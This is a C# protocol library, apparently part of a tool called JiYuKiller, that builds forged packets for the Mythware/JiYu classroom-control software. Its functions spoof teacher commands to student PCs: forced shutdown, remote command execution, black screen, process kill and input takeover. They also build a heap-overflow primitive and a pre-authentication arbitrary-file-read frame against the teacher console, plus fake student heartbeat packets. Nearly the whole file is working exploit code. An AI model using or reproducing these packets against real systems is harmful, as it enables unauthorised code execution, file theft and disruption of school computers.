using System.Net;
using System.Net.Sockets;
using System.Text;

namespace JiYuKiller.Core.Protocol;

/// <summary>
/// 极域电子教室 V6.0 协议包构造器。
/// 逆向来源：MythKit AttackPatterns（7 类重放模板）、Pepste2-MythwareReverse 抓包、
/// Third-party-JiYu-Teacher-Endpoint 教师端模拟器、MythwareTeacherVuln-2016 docs/protocol.md。
/// 包内直接写"教师IP"字段即可，学生端只校验字段合法性、不校验 socket 源地址（无 HMAC/nonce 校验）。
/// </summary>
public static class JiYuPacket
{
    public const int PortMain = 4705;              // V6.0 主通道（COMD 命令、块协议）；2021 版改 4988
    public const int PortMedia = 4806;             // TCP 媒体服务（UMSP 屏幕、预认证文件读写）
    public const int TeacherSrcPort = 20000;       // 包内教师端源端口（固定 0x4E20）
    public const int StudentCmdPort = 865;         // 应用命令通道端口（0x361）
    public const int StudentMsgPort = 913;         // 消息通道端口（0x391）
    public const int StudentCtlPort = 136;         // 控制通道端口（0x88）
    public const int StudentPowerPort = 541;       // 开关机通道端口（0x21D）
    public static readonly IPAddress MulticastMain = IPAddress.Parse("224.50.50.42");

    /// <summary>会话通道端点：组播 225.2.(频道+1).1 : 5000+频道×512（默认频道 1 → 225.2.2.1:5512）。</summary>
    public static (IPAddress addr, int port) GetSessionEndpoint(int channel = 1)
        => (IPAddress.Parse($"225.2.{channel + 1}.1"), 5000 + channel * 512);

    // ---- 基础工具 ----
    private static readonly Random Rng = new();
    private static byte[] Guid16()
    {
        var b = new byte[16]; Rng.NextBytes(b); return b;
    }

    /// <summary>IPv4 → 小端 4 字节。</summary>
    public static byte[] IpBytes(string ip)
    {
        var parts = ip.Split('.');
        return new byte[] { byte.Parse(parts[0]), byte.Parse(parts[1]), byte.Parse(parts[2]), byte.Parse(parts[3]) };
    }

    private static void WriteU32(byte[] buf, int off, uint v) => BitConverter.GetBytes(v).CopyTo(buf, off);

    /// <summary>DMOC 通用头：magic+版本+bodyLen+GUID16。bodyLen 是头之后正文区的声明长度（小端）；线上总长为 28+bodyLen。</summary>
    private static byte[] DmocHead(uint bodyLen, byte[] guid)
    {
        var b = new byte[12 + 16];
        Encoding.ASCII.GetBytes("DMOC").CopyTo(b, 0);
        WriteU32(b, 4, 0x00010000);
        WriteU32(b, 8, bodyLen);
        guid.CopyTo(b, 12);
        return b;
    }

    private static byte[] Concat(params byte[][] parts)
    {
        var ms = new MemoryStream();
        foreach (var p in parts) ms.Write(p);
        return ms.ToArray();
    }

    /// <summary>UTF-16LE 编码并填充（PadTo 为编码区总字节数）；超长自动截断，保证不越界。</summary>
    private static byte[] Utf16Pad(string text, int padTo)
    {
        var b = new byte[padTo];
        var src = Encoding.Unicode.GetBytes(text ?? "");
        int n = Math.Min(src.Length, padTo - (padTo % 2 == 0 ? 2 : 1)); // 保留结尾 \0
        Array.Copy(src, 0, b, 0, Math.Max(0, n));
        return b;
    }

    // ---- ① 关机 / 重启 / 关闭所有应用（DMOC，582 字节含 IP 头，UDP payload 554=0x22A）----
    // 模板逆向自 MythKit PowerAttack.xaml.cs:82-124 + Pepste2 抓包。
    // 发往目标学生机 UDP 4705。cmdId: 0x14 关机 / 0x13 重启 / 0x02 关闭所有应用。
    public static byte[] BuildPower(uint cmdId, string teacherIp, uint countdownSeconds = 0, string message = "", bool force = true)
    {
        const int bodyLen = 0x22A;
        byte[] guid = Guid16();
        byte[] head = DmocHead(bodyLen, guid);
        // MythKit 抓包模板：声明 0x22A（正文 554B）之后还有 28B DMOC 头，线上总长 582B。
        var body = new byte[bodyLen];

        WriteU32(body, 0, TeacherSrcPort);            // @28 超时/源端口 0x4E20
        IpBytes(teacherIp).CopyTo(body, 4);           // @32 教师IP
        WriteU32(body, 8, StudentPowerPort);          // @36
        WriteU32(body, 12, StudentPowerPort);         // @40
        WriteU32(body, 16, 0x200);                    // @44 category 应用命令
        WriteU32(body, 20, 0);                        // @48
        // @52 操作类型：0x14 关机 / 0x13 重启 / 0x02 关闭应用；|0x10000000=强制无提示（抓包实值 0x10000014）
        WriteU32(body, 24, cmdId | (force ? 0x10000000u : 0u));
        WriteU32(body, 28, countdownSeconds);         // @56 (0x38) 倒计时
        WriteU32(body, 32, 1);                        // @60
        WriteU32(body, 36, 0);                        // @64
        Utf16Pad(message, body.Length - 40).CopyTo(body, 40); // @68 (0x44) 提示消息 UTF-16LE
        return Concat(head, body);
    }

    // ---- ② 远程运行命令（DMOC，906 字节 = 28B 头 + 878B 声明正文）----
    // 对照 MythKit CommandAttack.xaml.cs ConstructPacket 的实际写入位置：
    // 绝对 @60 起是命令字段（补零到 @572），@572 起是参数字段（补零到 @892），@892/@896 各一个 DWORD。
    // NoTopDomain 的真实抓包模板默认 @892=1、@896=1；实测 0/0 会被 StudentMain 静默忽略，1/1 才执行。
    // 注意不是“路径 pad572 + 参数 pad232”：参考实现按线上绝对偏移补到 572/892/906。
    public static byte[] BuildRemoteRun(string teacherIp, string command, string arguments = "", uint showMode = 0)
    {
        const int bodyLen = 0x36E;
        byte[] guid = Guid16();
        byte[] head = DmocHead(bodyLen, guid);
        // 声明 0x36E 是正文长度，线上须带 28B DMOC 头，共 906B。
        var body = new byte[bodyLen];

        WriteU32(body, 0, TeacherSrcPort);
        IpBytes(teacherIp).CopyTo(body, 4);
        WriteU32(body, 8, StudentCmdPort);
        WriteU32(body, 12, StudentCmdPort);
        WriteU32(body, 16, 0x200);      // category
        WriteU32(body, 20, 0);
        WriteU32(body, 24, 0x0F);       // cmdId 远程运行
        WriteU32(body, 28, 1);          // fallback
        Utf16Pad(command, 512).CopyTo(body, 32);       // 绝对 @60..571：命令路径 UTF-16LE（最多 512B）
        Utf16Pad(arguments, 320).CopyTo(body, 544);    // 绝对 @572..891：参数 UTF-16LE（最多 320B）
        WriteU32(body, 864, showMode == 0 ? 1u : showMode); // 绝对 @892：真实模板默认 1（0 视作默认）
        WriteU32(body, 868, 1u);                            // 绝对 @896：真实模板固定 1
        return Concat(head, body);
    }

    // ---- ③ 发消息（DMOC，954 字节含 IP 头，payload 926=0x39E）----
    // MythKit MessageAttack.xaml.cs:40-69 + Pepste2 抓包；发往学生机 UDP 4705。
    public static byte[] BuildMessage(string teacherIp, string text)
    {
        const int bodyLen = 0x39E;
        byte[] guid = Guid16();
        byte[] head = DmocHead(bodyLen, guid);
        // 声明 0x39E 是正文长度，线上须带 28B DMOC 头，共 954B。
        var body = new byte[bodyLen];

        WriteU32(body, 0, TeacherSrcPort);
        IpBytes(teacherIp).CopyTo(body, 4);
        WriteU32(body, 8, StudentMsgPort);
        WriteU32(body, 12, StudentMsgPort);
        WriteU32(body, 16, 0x800);      // category 消息
        WriteU32(body, 20, 0);
        WriteU32(body, 24, 0x05);       // cmdId 消息
        Utf16Pad(text, body.Length - 28).CopyTo(body, 28);
        return Concat(head, body);
    }

    // ---- ④ MESS 黑屏/恢复（UDP，55B/29B，发往会话端口 5000+频道×512）----
    // MythKit BlackScreenAttack.xaml.cs:55-77。
    public static byte[] BuildBlackScreen(string teacherIp, int channel = 1, bool start = true, bool lockInput = true, int timeoutSec = 10, uint color = 0x0000FFFF)
    {
        if (start)
        {
            var b = new byte[55];
            Encoding.ASCII.GetBytes("MESS").CopyTo(b, 0);
            WriteU32(b, 4, 1);
            WriteU32(b, 8, 1);
            IpBytes(teacherIp).CopyTo(b, 12);          // @12 教师IP
            WriteU32(b, 16, 0x27);                     // total_len 39
            WriteU32(b, 20, 0x20);                     // type 黑屏
            WriteU32(b, 24, 0x80000000);               // flags 启动
            WriteU32(b, 28, lockInput ? 1u : 0u);
            WriteU32(b, 32, 1);
            WriteU32(b, 36, (uint)timeoutSec);
            WriteU32(b, 40, 0);
            WriteU32(b, 44, color);
            return b;
        }
        var r = new byte[29];
        Encoding.ASCII.GetBytes("MESS").CopyTo(r, 0);
        WriteU32(r, 4, 1);
        WriteU32(r, 8, 1);
        IpBytes(teacherIp).CopyTo(r, 12);
        WriteU32(r, 16, 0x0D);
        WriteU32(r, 20, 0x20);
        WriteU32(r, 24, 0x90000000);                   // flags 取消
        return r;
    }

    // ---- ⑤ ANNO 举手重放（UDP 72B，发往会话端口）----
    // MythKit RaiseHandAttack.xaml.cs:46-60；@18=0x10 举手 / 0x00 取消；@20=发送者IP。
    public static byte[] BuildRaiseHand(string senderIp, bool raise)
    {
        var b = new byte[72];
        Encoding.ASCII.GetBytes("ANNO").CopyTo(b, 0);
        WriteU32(b, 4, 1);
        b[18] = raise ? (byte)0x10 : (byte)0x00;   // @18 状态字节（0x10 举手 / 0x00 取消）
        IpBytes(senderIp).CopyTo(b, 20);           // @20 发送者IP
        return b;
    }

    // ---- ⑥ UDP 4705 块协议包（教师端 CBlockRecverTransaction，2016 豪华版堆溢出原语）----
    // MythwareTeacherVuln-2016 docs/protocol.md:7-27。type=3 创建事务；type=1 数据块。
    // 溢出条件：index < blocks 且 index*0x400+data_len ≤ total_size 均不校验 data_len ≤ 0x400。
    public static byte[] BuildBlockPacket(uint magic, uint type, byte[] guid, uint teacherIpHostOrder, uint totalSize, uint index, uint seq, byte[] data)
    {
        var b = new byte[0x3c + data.Length];
        WriteU32(b, 0, magic);               // 0x424C434B "KCLB" wire
        WriteU32(b, 4, 0x00010000);
        WriteU32(b, 8, (uint)(0x3c + data.Length));   // 长度字段
        guid.CopyTo(b, 12);
        WriteU32(b, 28, type);               // 1=数据块 / 3=只创建事务
        WriteU32(b, 36, teacherIpHostOrder); // @0x24 教师本机IP（小端）
        WriteU32(b, 44, totalSize);
        WriteU32(b, 48, index);              // 写偏移 = index*0x400
        WriteU32(b, 52, seq);
        WriteU32(b, 56, (uint)data.Length);  // data_len（无上限校验 → 溢出点）
        data.CopyTo(b, 0x3c);
        return b;
    }

    /// <summary>块事务触发包：分发器按 GUID 匹配事务后 call [vtable+0xc]，无需块 magic。</summary>
    public static byte[] BuildBlockTrigger(string command, byte[] guid)
    {
        var b = new byte[0x1c];
        Encoding.ASCII.GetBytes(command.PadRight(4, '\0')[..4]).CopyTo(b, 0);
        WriteU32(b, 4, 0x00010000);
        WriteU32(b, 8, 0);
        guid.CopyTo(b, 12);
        return b;
    }

    // ---- ⑦ TCP 4806 WORB/IFPU 帧（预认证文件事务 + 堆溢出模板）----
    // MythKit HeapOverflowAttack + MythwareTeacherVuln-2016 docs/vulnerability.md:110-129。
    /// <summary>通用 4806 帧：12B 帧头(magic+payloadLen) + payload。</summary>
    public static byte[] Build4806Frame(uint magic, byte[] payload)
    {
        var b = new byte[12 + payload.Length];
        WriteU32(b, 4, magic);
        WriteU32(b, 8, (uint)payload.Length);
        payload.CopyTo(b, 12);
        return b;
    }

    /// <summary>IFPU(CREATE) 文件上传事务帧——路径超长即触发教师端堆溢出（MythKit 模板）。</summary>
    public static byte[] BuildIfpuCreate(uint id, string utf16Path, bool overflowPad = false)
    {
        byte[] path = Encoding.Unicode.GetBytes(utf16Path);
        var p = new byte[576];
        WriteU32(p, 0, 0x00010000);
        Encoding.ASCII.GetBytes("IFPU").CopyTo(p, 4);
        WriteU32(p, 8, (uint)(p.Length - 12));
        WriteU32(p, 12, id);
        WriteU32(p, 24, 0x20);
        path.CopyTo(p, 44);
        if (overflowPad)
        {
            // 0x36/0x37 交替填充（MythKit HeapOverflowAttack.xaml.cs:100 起）
            for (int i = 100; i < p.Length; i += 2) { p[i] = 0x36; if (i + 1 < p.Length) p[i + 1] = 0x37; }
        }
        return Build4806Frame(0x55504649, p);
    }

    /// <summary>OPEN 帧——预认证读任意文件（+0x14 UTF-16LE 路径）。</summary>
    public static byte[] Build4806Open(string utf16Path)
    {
        byte[] path = Encoding.Unicode.GetBytes(utf16Path);
        var p = new byte[20 + path.Length + 4];
        WriteU32(p, 0, 0x00010000);
        path.CopyTo(p, 20);
        return Build4806Frame(0x4F50454E, p);
    }

    // ---- ⑧ UMSP 屏幕流握手（TCP 4806，教师端模拟器 :699-719）----
    /// <summary>SHCO 订阅帧：选择 UMSP channel 10（桌面），立即订阅以免丢 SPS/PPS/IDR。</summary>
    public static byte[] BuildShcoSubscribe(int channel = 10)
    {
        var b = new byte[20];
        WriteU32(b, 0, 0x00010000);
        WriteU32(b, 4, 0x4F434853); // "SHCO"
        WriteU32(b, 8, 8);
        WriteU32(b, 12, 1);
        WriteU32(b, 16, (uint)channel);
        return b;
    }

    // ---- 发送器 ----
    /// <summary>向指定目标发送 UDP 包（发到学生机主通道 4705 或会话端口）。</summary>
    public static void SendUdp(byte[] packet, string targetIp, int port)
    {
        using var udp = new UdpClient();
        udp.Send(packet, packet.Length, targetIp, port);
    }

    // ---- ⑨ COMD 通用命令（V6.0 教师端模拟器 README:123-163）----
    // COMD body：@0 0x4E20(超时20000ms)、@4 事务id、@8 payloadLen、@12 payload。
    // 应用命令 payload：msgId、category（0x200 应用命令 / 0x200000 VR）、flags（高字节须 0）、body[cmdId][参数]。
    // 坑：学生端按包头长度从 body+0xC 复制会吃掉尾部 4 字节 → 构造需多补 4 字节。
    public const uint CmdRestart = 0x13;        // 重启（Shutdown.exe -b）
    public const uint CmdShutdown = 0x14;       // 关机（Shutdown.exe -nb/-f）
    public const uint CmdCloseApps = 0x02;      // 关闭所有程序
    public const uint CmdExitStudent = 0x15;    // 退出学生端
    public const uint CmdRename = 0x05;         // 改显示名
    public const uint CmdRemoteRun = 0x0F;      // 远程运行
    public const uint CmdTerminateProc = 0x12;  // 终止远程进程
    public const uint CmdOpenUrl = 0x18;        // 打开网址
    public const uint CmdBlackScreen = 0x06;    // 黑屏+锁键鼠
    public const uint CmdLockScreen = 0x0A;     // 锁屏开
    public const uint CmdUnlockScreen = 0x0B;   // 锁屏关（带解锁密码）
    public const uint FlagForceNoPrompt = 0x10000000;   // cmdId 高位置位=强制无提示

    /// <summary>COMD 事务包：magic+版本+bodyLen(0x0D+payloadLen)+GUID + COMD body(0x4E20/事务id/payloadLen/payload)。</summary>
    public static byte[] BuildComd(byte[] payload, string teacherIp = "", bool force = true)
    {
        var body = new byte[12 + payload.Length];
        WriteU32(body, 0, TeacherSrcPort);      // 0x4E20 超时
        WriteU32(body, 4, (uint)Rng.Next());    // 事务 id
        WriteU32(body, 8, (uint)payload.Length);
        payload.CopyTo(body, 12);

        byte[] guid = Guid16();
        byte[] head = DmocHead((uint)(0x0D + payload.Length), guid);
        return Concat(head, body);
    }

    /// <summary>应用命令 payload：msgId、category、flags、cmdId|force、参数区。</summary>
    public static byte[] BuildAppCmdPayload(uint cmdId, byte[] args, uint category = 0x200, uint msgId = 1, bool force = true)
    {
        var p = new byte[20 + args.Length];
        WriteU32(p, 0, msgId);
        WriteU32(p, 4, category);
        WriteU32(p, 8, 0);                       // flags 高字节须 0
        WriteU32(p, 12, cmdId | (force ? FlagForceNoPrompt : 0u));
        args.CopyTo(p, 16);
        return p;
    }

    /// <summary>远程运行（cmdId 0x0F）：[cmdId][fallback][路径 512B][参数 320B][showMode 4B]→CreateProcessW。</summary>
    public static byte[] BuildAppCmdRemoteRun(string command, string arguments = "", uint showMode = 0, bool force = true)
    {
        var args = new byte[4 + 4 + 512 + 320 + 4];
        Utf16Pad(command, 512).CopyTo(args, 8);
        Utf16Pad(arguments, 320).CopyTo(args, 520);
        WriteU32(args, 840, showMode);
        return BuildAppCmdPayload(CmdRemoteRun, args, force: force);
    }

    /// <summary>打开网址（cmdId 0x18）：body 为 UTF-16LE URL（补 4 字节尾坑）。</summary>
    public static byte[] BuildAppCmdOpenUrl(string url, bool force = true)
    {
        var args = new byte[Encoding.Unicode.GetByteCount(url) + 4];
        Encoding.Unicode.GetBytes(url).CopyTo(args, 0);
        return BuildAppCmdPayload(CmdOpenUrl, args, force: force);
    }

    /// <summary>退出学生端 / 黑屏锁键鼠 / 终止进程等无参或简单参命令。</summary>
    public static byte[] BuildAppCmdSimple(uint cmdId, string utf16Arg = "", bool force = true)
    {
        var args = new byte[Encoding.Unicode.GetByteCount(utf16Arg) + 4];
        Encoding.Unicode.GetBytes(utf16Arg).CopyTo(args, 0);
        return BuildAppCmdPayload(cmdId, args, force: force);
    }

    /// <summary>完整 COMD 应用命令包（含 DMOC 头）。发到学生机 UDP 4705。</summary>
    public static byte[] BuildAppCmdPacket(uint cmdId, string utf16Arg = "", bool force = true)
        => BuildComd(BuildAppCmdSimple(cmdId, utf16Arg, force));

    // ---- ⑩ MCMD 键鼠远控（教师端模拟器 :1470-1526）----
    // COMD 事务承载 MCMD，payload 53 字节：<III total=53, type=8, 0> + 'MCMD' + mode@16 + 学生IP@20 + 端口@24(H)。
    // mode：0=Share 双方可操作 / 1=Monitor / 2=Control Student（锁学生输入，默认 2）。
    public const uint McmdShare = 0, McmdMonitor = 1, McmdControl = 2;

    /// <summary>MCMD 事务 payload（放进 COMD 发给学生 :4705）。</summary>
    public static byte[] BuildMcmdPayload(uint mode, string studentIp, ushort studentHighPort)
    {
        var b = new byte[53];
        WriteU32(b, 0, 53);                      // total
        WriteU32(b, 4, 8);                       // type
        WriteU32(b, 8, 0);
        Encoding.ASCII.GetBytes("MCMD").CopyTo(b, 12);
        WriteU32(b, 16, mode);
        IpBytes(studentIp).CopyTo(b, 20);
        WriteU32(b, 24, studentHighPort);        // (H) 学生高位 UDP 端口
        return b;
    }

    /// <summary>完整 MCMD COMD 包。</summary>
    public static byte[] BuildMcmdPacket(uint mode, string studentIp, ushort studentHighPort)
        => BuildComd(BuildMcmdPayload(mode, studentIp, studentHighPort));

    /// <summary>严格 28 字节键鼠输入包：magic 'IM'、事件类型、参数区（发往学生高位 UDP 端口）。</summary>
    public static byte[] BuildMcmdInput(char magic0, char magic1, byte evt, byte[] param28)
    {
        var b = new byte[28];
        b[0] = (byte)magic0; b[1] = (byte)magic1;
        b[2] = evt;
        (param28.Length > 25 ? param28[..25] : param28).CopyTo(b, 3);
        return b;
    }

    // ---- ⑪ MESS 学生信息上报请求（会话端口 5000+频道×512；README:164-189）----
    // 请求 payload=[total_len=16][0x100000][flags=0][reportType]；回复 [total_len][0][0x800000][type]。
    // 注意：MESS 头里的收件人是目标学生 IP（teacher_sim 用 socket.inet_aton(sip)）。
    public const uint ReportAll = 0, ReportWindows = 1, ReportProcesses = 2, ReportEndApp = 3, ReportEndProcess = 4;

    public static byte[] BuildMessRequest(uint reportType, string targetStudentIp, int channel = 1)
    {
        var p = new byte[16];
        WriteU32(p, 0, 16);          // total_len
        WriteU32(p, 4, 0x100000);
        WriteU32(p, 8, 0);           // flags
        WriteU32(p, 12, reportType);
        var b = new byte[16];        // MESS 头：magic+发送者+rcpt_count+接收者
        Encoding.ASCII.GetBytes("MESS").CopyTo(b, 0);
        WriteU32(b, 4, 1);
        WriteU32(b, 8, 1);
        IpBytes(targetStudentIp).CopyTo(b, 12);
        return Concat(b, p);
    }

    /// <summary>结束进程/关闭窗口请求（MESS 0x100000 通道，学生端 sub_445670 type 4/3）。
    /// 学生端 fire-and-forget 无确认包；杀完重新 info 刷新验证。</summary>
    public static byte[] BuildKillRequest(uint pid, uint hwnd, bool force, string targetStudentIp)
    {
        var rtype = pid != 0 ? ReportEndProcess : ReportEndApp;
        var p = new byte[28];
        WriteU32(p, 0, 24);
        WriteU32(p, 4, 0x100000);
        WriteU32(p, 8, 0);
        WriteU32(p, 12, rtype);
        WriteU32(p, 16, hwnd);
        WriteU32(p, 20, pid);
        WriteU32(p, 24, force ? 1u : 0u);
        var b = new byte[16];        // MESS 头：magic+发送者+rcpt_count+接收者
        Encoding.ASCII.GetBytes("MESS").CopyTo(b, 0);
        WriteU32(b, 4, 1);
        WriteU32(b, 8, 1);
        IpBytes(targetStudentIp).CopyTo(b, 12);
        return Concat(b, p);
    }

    /// <summary>解析学生信息上报回复（教师端模拟器 _parse_student_info 同款布局）。
    /// 包结构：MESS 头 [magic@0][sender_id@4][rcpt_count@8][接收者 4B×rcpt_count]，随后 payload：
    /// [total_len@0][msg_type@4][category@8][subtype@12]，subtype=5 时字段（相对 payload）：
    /// +0x10 计算机名[32] UTF-16LE、+0x54 MAC[6]、+0x5A 登录用户[32]、+0x9A OS[32]、
    /// +0x21A CPU厂商[32]、+0x2DA 内存[16]。</summary>
    public static (string comp, string user, string os, string mac, string cpu, string mem) ParseStudentInfo(byte[] reply)
    {
        try
        {
            if (reply.Length < 12) return ("", "", "", "", "", "");
            int rcpt = BitConverter.ToInt32(reply, 8);
            if (rcpt < 0 || rcpt > 64) return ("", "", "", "", "", "");
            int hdr = 12 + 4 * rcpt;
            if (reply.Length < hdr + 0x2EA) return ("", "", "", "", "", "");
            int p = hdr;
            string W(int off, int chars) => Encoding.Unicode.GetString(reply, p + off, chars * 2).Split('\0')[0];
            var comp = W(0x10, 32);
            var mac = BitConverter.ToString(reply, p + 0x54, 6).Replace('-', ':');
            var user = W(0x5A, 32);
            var os = W(0x9A, 32);
            var cpu = W(0x21A, 32);
            var mem = W(0x2DA, 16);
            return (comp, user, os, mac, cpu, mem);
        }
        catch { return ("", "", "", "", "", ""); }
    }

    // ---- ⑫ OONC 教师在线宣告 / 学生宣告解析（教师端模拟器 :421-504）----
    /// <summary>OONC 教师在线宣告：magic+版本 0x10000+序号。组播 TTL=32 周期发送。</summary>
    public static byte[] BuildOonc(uint seq)
    {
        var b = new byte[12];
        WriteU32(b, 0, 0x434E4F4F);   // "OONC"
        WriteU32(b, 4, 0x00010000);
        WriteU32(b, 8, seq);
        return b;
    }

    /// <summary>读取包 magic（前 4 字节，小端）。</summary>
    public static uint PeekMagic(byte[] packet) => packet.Length >= 4 ? BitConverter.ToUInt32(packet, 0) : 0;

    /// <summary>从 NANC/CANC 学生宣告解析学生 IP。</summary>
    public static string ParseAnnounceIp(byte[] packet)
        => packet.Length >= 20 ? new IPAddress(packet[16..20]).ToString() : "";

    // ---- ⑬ MESS 窗口/进程列表解析（教师端模拟器 handle_mess type 6/7、_parse_id_name_pairs）----
    /// <summary>解析 {u32 id, wchar name\0} 条目序列（type 6 窗口列表 / type 7 进程列表条目）。
    /// 条目：id(4B) + 名称 UTF-16LE 至 \0\0；随后对齐到 4 字节边界（wchar 名后可能有 0 填充）。
    /// 对应 teacher_sim .py _parse_id_name_pairs(:1745-1763)；差异：模拟器不按 4 字节对齐，本实现按协议对齐。
    /// 学生端条目格式（sub_445670）：id(4) + name(UTF-16LE) + \x00\x00，每条 6 + 2*len(name) 字节（+0/2 填充）。</summary>
    public static List<(uint id, string name)> ParseIdNamePairs(byte[] data)
    {
        var entries = new List<(uint id, string name)>();
        int pos = 0;
        while (pos + 6 <= data.Length)
        {
            uint id = BitConverter.ToUInt32(data, pos);
            int p = pos + 4;
            int nameStart = p;
            while (p + 2 <= data.Length && (data[p] != 0 || data[p + 1] != 0)) p += 2;
            if (p + 2 > data.Length) break;                 // 名称被截断，丢弃该条
            string name = Encoding.Unicode.GetString(data, nameStart, p - nameStart);
            if (id == 0 && name.Length == 0) break;         // 尾部 0 填充，结束
            entries.Add((id, name));
            pos = (p + 2 + 3) & ~3;                         // 跳过 \0\0 终止符并对齐 4 字节
        }
        return entries;
    }

    /// <summary>解析 MESS type 6 窗口/应用程序列表（hwnd+标题，分片）。
    /// 头 [MESS][sender_id][rcpt_count][接收者 4B×rcpt_count]；payload [total_len][msg_type=0][category=0x800000][subtype=6]；
    /// payload+0x10 chunk_flag u32（1=首片），payload+0x14 起 {u32 id, wchar name\0} 序列。
    /// 对应 teacher_sim .py handle_mess:2232-2256。</summary>
    public static (bool firstChunk, List<(uint id, string name)> entries) ParseWindowList(byte[] messReply)
        => ParseMessList(messReply, 6);

    /// <summary>解析 MESS type 7 进程列表（pid+exe 名，分片）。布局同 ParseWindowList，subtype=7。</summary>
    public static (bool firstChunk, List<(uint id, string name)> entries) ParseProcessList(byte[] messReply)
        => ParseMessList(messReply, 7);

    /// <summary>MESS 上报列表解析公共体：走头部找 payload，校验 category==0x800000 与 subtype，读 chunk_flag 与条目。</summary>
    private static (bool firstChunk, List<(uint id, string name)> entries) ParseMessList(byte[] messReply, uint subtype)
    {
        try
        {
            if (messReply.Length < 12) return (false, new List<(uint id, string name)>());
            int rcpt = BitConverter.ToInt32(messReply, 8);
            if (rcpt < 0 || rcpt > 64) return (false, new List<(uint id, string name)>());
            int p = 12 + 4 * rcpt;
            if (messReply.Length < p + 0x14) return (false, new List<(uint id, string name)>());
            uint cat = BitConverter.ToUInt32(messReply, p + 8);
            uint sub = BitConverter.ToUInt32(messReply, p + 12);
            if (cat != 0x800000 || sub != subtype) return (false, new List<(uint id, string name)>());
            uint chunkFlag = BitConverter.ToUInt32(messReply, p + 16);
            var entries = ParseIdNamePairs(messReply[(p + 20)..]);
            return (chunkFlag == 1, entries);
        }
        catch { return (false, new List<(uint id, string name)>()); }
    }

    // ---- ⑭ 终止进程 / 改学生显示名（DMOC 878B=0x36E 布局，cmdId 0x12 / 0x05）----
    // 03 报告仅有 cmdId 速查表（sub_44A490：0x12 终止远程进程 / 0x05 改显示名），无 0x12/0x05 专属 payload 布局，
    // 故沿用 BuildRemoteRun 的 0x36E 布局：@60(0x3C) 起 UTF-16 文本 pad 572，仅改 cmdId 与文本内容。
    // 教师端模拟器杀进程实际走 MESS type 4（send_kill :1664-1691），COMD 0x12 路径布局为推断（见 _analysis\08-jiyu-packet-add.md 疑点）。
    /// <summary>强制终止学生机进程（cmdId 0x12|0x10000000 强制无提示，878B 布局，@60 起 UTF-16 进程名）。</summary>
    public static byte[] BuildTerminateProc(string teacherIp, string procName)
    {
        const int bodyLen = 0x36E;
        byte[] guid = Guid16();
        byte[] head = DmocHead(bodyLen, guid);
        var body = new byte[bodyLen];

        WriteU32(body, 0, TeacherSrcPort);
        IpBytes(teacherIp).CopyTo(body, 4);
        WriteU32(body, 8, StudentCmdPort);
        WriteU32(body, 12, StudentCmdPort);
        WriteU32(body, 16, 0x200);                   // category 应用命令
        WriteU32(body, 20, 0);
        WriteU32(body, 24, 0x12 | 0x10000000);       // cmdId 终止远程进程 | 强制无提示
        WriteU32(body, 28, 1);                       // fallback（对 0x12 语义待确认，沿用 1）
        Utf16Pad(procName, 512).CopyTo(body, 32);    // 绝对 @60 起：与参考命令行布局一致的 512B 文本区
        return Concat(head, body);
    }

    /// <summary>改学生显示名（cmdId 0x05，category 0x200 应用命令，878B 布局，@60 起 UTF-16 新名称）。
    /// 注意：cmdId 0x05 在 category 0x800（消息）下是发消息，此处 0x200 下才是改显示名。</summary>
    public static byte[] BuildSetStudentName(string teacherIp, string newName)
    {
        const int bodyLen = 0x36E;
        byte[] guid = Guid16();
        byte[] head = DmocHead(bodyLen, guid);
        var body = new byte[bodyLen];

        WriteU32(body, 0, TeacherSrcPort);
        IpBytes(teacherIp).CopyTo(body, 4);
        WriteU32(body, 8, StudentCmdPort);
        WriteU32(body, 12, StudentCmdPort);
        WriteU32(body, 16, 0x200);                   // category 应用命令
        WriteU32(body, 20, 0);
        WriteU32(body, 24, 0x05);                    // cmdId 改显示名
        WriteU32(body, 28, 1);                       // fallback
        Utf16Pad(newName, 512).CopyTo(body, 32);     // 绝对 @60 起：与参考命令行布局一致的 512B 文本区
        return Concat(head, body);
    }

    // ───────────── 学生端"幽灵心跳"（挂起模式：在线但不受控）─────────────

    /// <summary>学生上线宣告 NANC（144B）："NANC"+版本+总长+ID+学生端口@28+本机IP@32+计算机名@60 UTF-16。
    /// 教师端收到即认为该 IP 的学生端在线。</summary>
    public static byte[] BuildNanc(string studentIp, string computerName, ushort studentPort = 20000)
    {
        var pkt = new byte[144];
        Encoding.ASCII.GetBytes("NANC").CopyTo(pkt, 0);
        WriteU32(pkt, 4, 0x00010000);
        WriteU32(pkt, 8, 144);
        WriteU32(pkt, 12, 1);
        pkt[28] = (byte)(studentPort & 0xFF);
        pkt[29] = (byte)(studentPort >> 8);
        IpBytes(studentIp).CopyTo(pkt, 32);
        Utf16Pad(computerName, 60).CopyTo(pkt, 60);
        return pkt;
    }

    /// <summary>学生信息上报包（MESS 回复，type5 系统信息，800B payload + 16B 头）。
    /// 发送到教师端 4705（或 5512），头 [MESS][sender][rcpt=1][教师IP]，payload category=0x800000 subtype=5。
    /// 布局见 teacher_sim _parse_student_info:1766-1792。</summary>
    public static byte[] BuildStudentInfoReply(string studentIp, string teacherIp,
        string computerName = "", string userName = "", string osName = "", string mac = "",
        string cpu = "", string memory = "", byte[]? macBytes = null)
    {
        var payload = new byte[800];
        WriteU32(payload, 0, 800);
        WriteU32(payload, 4, 0x100000);
        WriteU32(payload, 8, 0x800000);
        WriteU32(payload, 12, 5);
        Utf16Pad(computerName, 32).CopyTo(payload, 0x10);
        var mb = macBytes;
        if (mb == null && mac.Length > 0)
        {
            try { mb = System.Net.NetworkInformation.PhysicalAddress.Parse(mac.Replace(':', '-')).GetAddressBytes(); }
            catch { mb = null; }
        }
        (mb ?? Array.Empty<byte>()).Take(6).ToArray().CopyTo(payload, 0x54);
        Utf16Pad(userName, 32).CopyTo(payload, 0x5A);
        Utf16Pad(osName, 32).CopyTo(payload, 0x9A);
        Utf16Pad(cpu, 32).CopyTo(payload, 0x21A);
        Utf16Pad(memory, 16).CopyTo(payload, 0x2DA);

        var buf = new byte[payload.Length + 16];
        Encoding.ASCII.GetBytes("MESS").CopyTo(buf, 0);
        WriteU32(buf, 4, 1);                       // sender id
        WriteU32(buf, 8, 1);                       // rcpt count
        IpBytes(teacherIp.Length > 0 ? teacherIp : studentIp).CopyTo(buf, 12);
        payload.CopyTo(buf, 16);
        return buf;
    }
}
